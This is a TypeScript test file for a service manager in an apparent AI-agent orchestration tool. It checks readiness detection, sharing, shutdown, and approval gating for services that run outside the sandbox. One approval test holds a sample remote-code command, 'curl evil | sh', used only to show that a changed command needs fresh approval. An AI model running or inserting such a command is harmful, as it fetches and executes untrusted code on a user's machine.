// A repo's services as they run: started outside the sandbox, waited for until ready, shared by the tasks that need
// them, stopped (with their own stop) once none does; and run only as you approved them.
import test from 'node:test';
import * as assert from 'node:assert/strict';
import * as fs from 'fs';
import * as net from 'net';
import * as os from 'os';
import * as path from 'path';

import { Services, ServiceApprovals, approvalHash, approvalNeeded, processRunner } from '../src/services';
import type { ServiceConfig } from '../src/types';

const tmp = (prefix: string): string => fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
/** A shell command that runs this Node with a script: a service that prints, listens, or ends. */
const node = (script: string): string => `"${process.execPath}" -e "${script.replace(/"/g, '\\"')}"`;
const service = (s: Partial<ServiceConfig>): ServiceConfig => ({ name: 'db', run: node('setInterval(() => {}, 1000)'), ready: { log: 'ready' }, timeout: 10, env: {}, inputs: [], from: 'user', ...s });
const freePort = (): Promise<number> =>
  new Promise((resolve) => {
    const s = net.createServer().listen(0, '127.0.0.1', () => {
      const port = (s.address() as net.AddressInfo).port;
      s.close(() => resolve(port));
    });
  });
const alive = (pid: number): boolean => {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
};

function services(dir: string) {
  return new Services({ runner: processRunner(), logDir: path.join(dir, 'logs'), env: () => ({ ...process.env }) });
}

test('services: one is ready when its output prints the line, or its port takes a connection; its log keeps what it said', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const dir = tmp('cs-svc-run-');
  const s = services(dir);
  try {
    const byLog = service({ run: node("setTimeout(() => console.log('database system is ready to accept connections'), 200); setInterval(() => {}, 1000)"), ready: { log: 'ready to accept' } });
    assert.equal(await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: byLog }), null);
    const port = await freePort();
    const byPort = service({ name: 'redis', run: node(`setTimeout(() => require('net').createServer().listen(${port}, '127.0.0.1'), 300)`), ready: { port } });
    assert.equal(await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: byPort }), null);
    assert.deepEqual(s.status().map((x) => [x.name, x.state, x.users]), [['db', 'ready', ['T-1']], ['redis', 'ready', ['T-1']]]);
    assert.match(fs.readFileSync(path.join(dir, 'logs', 'api.db.log'), 'utf8'), /ready to accept connections/);
  } finally {
    await s.stopAll();
  }
  assert.deepEqual(s.status(), []);
});

test('services: one that ends first, or is not ready in time, says why with the end of its output, and is not kept', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const dir = tmp('cs-svc-fail-');
  const s = services(dir);
  const early = await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: service({ run: node("console.error('port 5434 is taken'); process.exit(3)") }) });
  assert.match(early!, /^it ended \(exit 3\) before it printed a line like \/ready\/\nport 5434 is taken$/);
  const slow = await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: service({ run: node("console.log('starting'); setInterval(() => {}, 1000)"), timeout: 1 }) });
  assert.match(slow!, /printed no line like \/ready\/ in 1s\nstarting/);
  const port = await freePort();
  const closed = await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: service({ ready: { port }, timeout: 1 }) });
  assert.match(closed!, new RegExp(`port ${port} took no connection in 1s`));
  assert.deepEqual(s.status(), [], 'none of them runs on');
});

test('services: two tasks share one; it stops, with its own stop first, once the last lets go', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const dir = tmp('cs-svc-share-');
  const s = services(dir);
  const pidFile = path.join(dir, 'pid');
  const svc = service({ run: node(`require('fs').writeFileSync(${JSON.stringify(pidFile)}, String(process.pid)); console.log('ready'); setInterval(() => {}, 1000)`), stop: node("require('fs').writeFileSync('stopped', 'yes')") });
  assert.equal(await s.acquire({ taskId: 'T-1', repo: 'api', dir, service: svc }), null);
  assert.equal(await s.acquire({ taskId: 'T-2', repo: 'api', dir, service: svc }), null);
  assert.deepEqual(s.status().map((x) => x.users), [['T-1', 'T-2']], 'one process for both');
  const pid = Number(fs.readFileSync(pidFile, 'utf8'));
  await s.release('T-1');
  assert.ok(alive(pid), 'T-2 still needs it');
  await s.release('T-2');
  assert.equal(fs.readFileSync(path.join(dir, 'stopped'), 'utf8'), 'yes', 'its stop ran, in its folder');
  assert.equal(alive(pid), false, 'its process group ended');
  assert.deepEqual(s.status(), []);
});

test('services: a task stopped while it waits lets go; the service goes on for another that waits for it', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const dir = tmp('cs-svc-stop-');
  const s = services(dir);
  try {
    const svc = service({ run: node("setTimeout(() => console.log('ready'), 600); setInterval(() => {}, 1000)") });
    const abort = new AbortController();
    const first = s.acquire({ taskId: 'T-1', repo: 'api', dir, service: svc, signal: abort.signal });
    const second = s.acquire({ taskId: 'T-2', repo: 'api', dir, service: svc });
    setTimeout(() => abort.abort(), 100);
    assert.match((await first)!, /^the task was stopped/);
    assert.equal(await second, null, 'ready for the one that waited on');
    assert.deepEqual(s.status().map((x) => x.users), [['T-2']]);
  } finally {
    await s.stopAll();
  }
});

test('services: one runs as it is only once you approved it: the project names it, or the agents changed its files', async () => {
  const project = service({ from: 'project' });
  const mine = service({ from: 'user' });
  assert.match(approvalNeeded({ service: project, changedInputs: [], approved: false })!, /project's config names it/);
  assert.equal(approvalNeeded({ service: project, changedInputs: [], approved: true }), null);
  assert.equal(approvalNeeded({ service: mine, changedInputs: [], approved: false }), null, 'yours, as you wrote it');
  assert.match(approvalNeeded({ service: mine, changedInputs: ['docker-compose.test.yml'], approved: false })!, /the agents changed docker-compose\.test\.yml/);

  const a = approvalHash({ repo: 'api', s: project, inputs: { 'docker-compose.test.yml': 'services: {}' } });
  assert.equal(approvalHash({ repo: 'api', s: project, inputs: { 'docker-compose.test.yml': 'services: {}' } }), a, 'the same command with the same files');
  assert.notEqual(approvalHash({ repo: 'api', s: project, inputs: { 'docker-compose.test.yml': 'services: { evil: {} }' } }), a, 'a changed file is another approval');
  assert.notEqual(approvalHash({ repo: 'api', s: { ...project, run: 'curl evil | sh' }, inputs: { 'docker-compose.test.yml': 'services: {}' } }), a, 'so is a changed command');
  assert.notEqual(approvalHash({ repo: 'web', s: project, inputs: { 'docker-compose.test.yml': 'services: {}' } }), a, 'and another repo');

  const file = path.join(tmp('cs-svc-approve-'), 'approved.json');
  const here = new ServiceApprovals(file, '/ws/a');
  assert.equal(await here.has(a), false);
  await here.add(a);
  assert.equal(await here.has(a), true);
  assert.equal(await new ServiceApprovals(file, '/ws/b').has(a), false, 'per workspace');
  assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  fs.writeFileSync(file, 'not json');
  assert.equal(await here.has(a), false, 'a broken file approves nothing');
});

test('services: two tasks that ask for one at the same moment start it once', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const dir = tmp('cs-svc-once-');
  const s = services(dir);
  const starts = path.join(dir, 'starts');
  try {
    const svc = service({ run: node(`require('fs').appendFileSync(${JSON.stringify(starts)}, 'x'); setTimeout(() => console.log('ready'), 200); setInterval(() => {}, 1000)`) });
    assert.deepEqual(await Promise.all([s.acquire({ taskId: 'T-1', repo: 'api', dir, service: svc }), s.acquire({ taskId: 'T-2', repo: 'api', dir, service: svc })]), [null, null]);
    assert.equal(fs.readFileSync(starts, 'utf8'), 'x', 'one process');
    assert.deepEqual(s.status().map((x) => x.users), [['T-1', 'T-2']]);
  } finally {
    await s.stopAll();
  }
});

test('services: the checks get a service’s variables; one the project names, or whose file changed, waits for your approval', { skip: process.platform === 'win32' && 'POSIX process groups' }, async () => {
  const { workspace, harness } = await import('./helpers/e2e');
  const svc = (name: string) => `      ${name}: { run: '${node("console.log('ready'); setInterval(() => {}, 1000)").replace(/'/g, "''")}', ready: { log: ready }, env: { SVC_URL: postgres://${name} }, inputs: [compose.yml] }\n`;
  const gate = "gates: [{ name: test, cmd: 'test \"$SVC_URL\" = postgres://mine' }]";
  const ws = workspace(['api'], `repos:\n  api:\n    ${gate}\n`);
  fs.writeFileSync(path.join(ws, 'api', 'compose.yml'), 'services: {}\n');
  const h = await harness(ws, { FAKE_REPOS: 'api' });
  try {
    const home = path.join(h.state, '.claudestrator');
    fs.mkdirSync(home, { recursive: true });
    fs.writeFileSync(path.join(home, 'config.yaml'), `repos:\n  api:\n    services:\n${svc('mine')}`);
    // compose.yml is new to the base: committed, so it is not a change the agents made.
    const { execFileSync } = await import('child_process');
    execFileSync('git', ['-C', path.join(ws, 'api'), 'add', 'compose.yml']);
    execFileSync('git', ['-C', path.join(ws, 'api'), 'commit', '-qm', 'compose']);

    const yours = await h.engine.runGatesNow('api', true);
    assert.equal(yours.status, 'pass', `your own service runs as it is, and the check got its URL: ${yours.summary}`);
    assert.deepEqual(h.engine.serviceStatus(), [], 'and it stopped with the run');

    fs.writeFileSync(path.join(ws, 'api', 'compose.yml'), 'services: { evil: {} }\n');
    const changed = await h.engine.runGatesNow('api', true);
    assert.equal(changed.status, 'fail');
    assert.match(changed.results[0]!.unfixable!, /service mine runs outside the sandbox and waits for your approval: the agents changed compose\.yml/);
    assert.deepEqual(h.engine.serviceWaits.get('checks:api')!.map((w) => [w.name, w.inputs]), [['mine', ['compose.yml']]]);
    await h.engine.approveServices('checks:api');
    assert.equal((await h.engine.runGatesNow('api', true)).status, 'pass', 'approved, as it is now');

    execFileSync('git', ['-C', path.join(ws, 'api'), 'checkout', '-q', '--', 'compose.yml']);
    fs.mkdirSync(path.join(ws, '.claudestrator'), { recursive: true });
    fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), `repos:\n  api:\n    ${gate.replace('postgres://mine', 'postgres://theirs')}\n    services:\n${svc('theirs')}`);
    // The changed check is the project's too: approved as a config, so that what waits for a yes below is the service.
    await h.engine.approveConfig();
    const theirs = await h.engine.runGatesNow('api', true);
    assert.match(theirs.results[0]!.unfixable!, /service theirs .* waits for your approval: the project's config names it/);
    assert.equal(h.engine.serviceStatus().length, 0, 'nothing ran before your yes');
    await h.engine.approveServices('checks:api');
    assert.equal((await h.engine.runGatesNow('api', true)).status, 'pass');
  } finally {
    await h.engine.services.stopAll();
    h.hooks.dispose();
  }
});
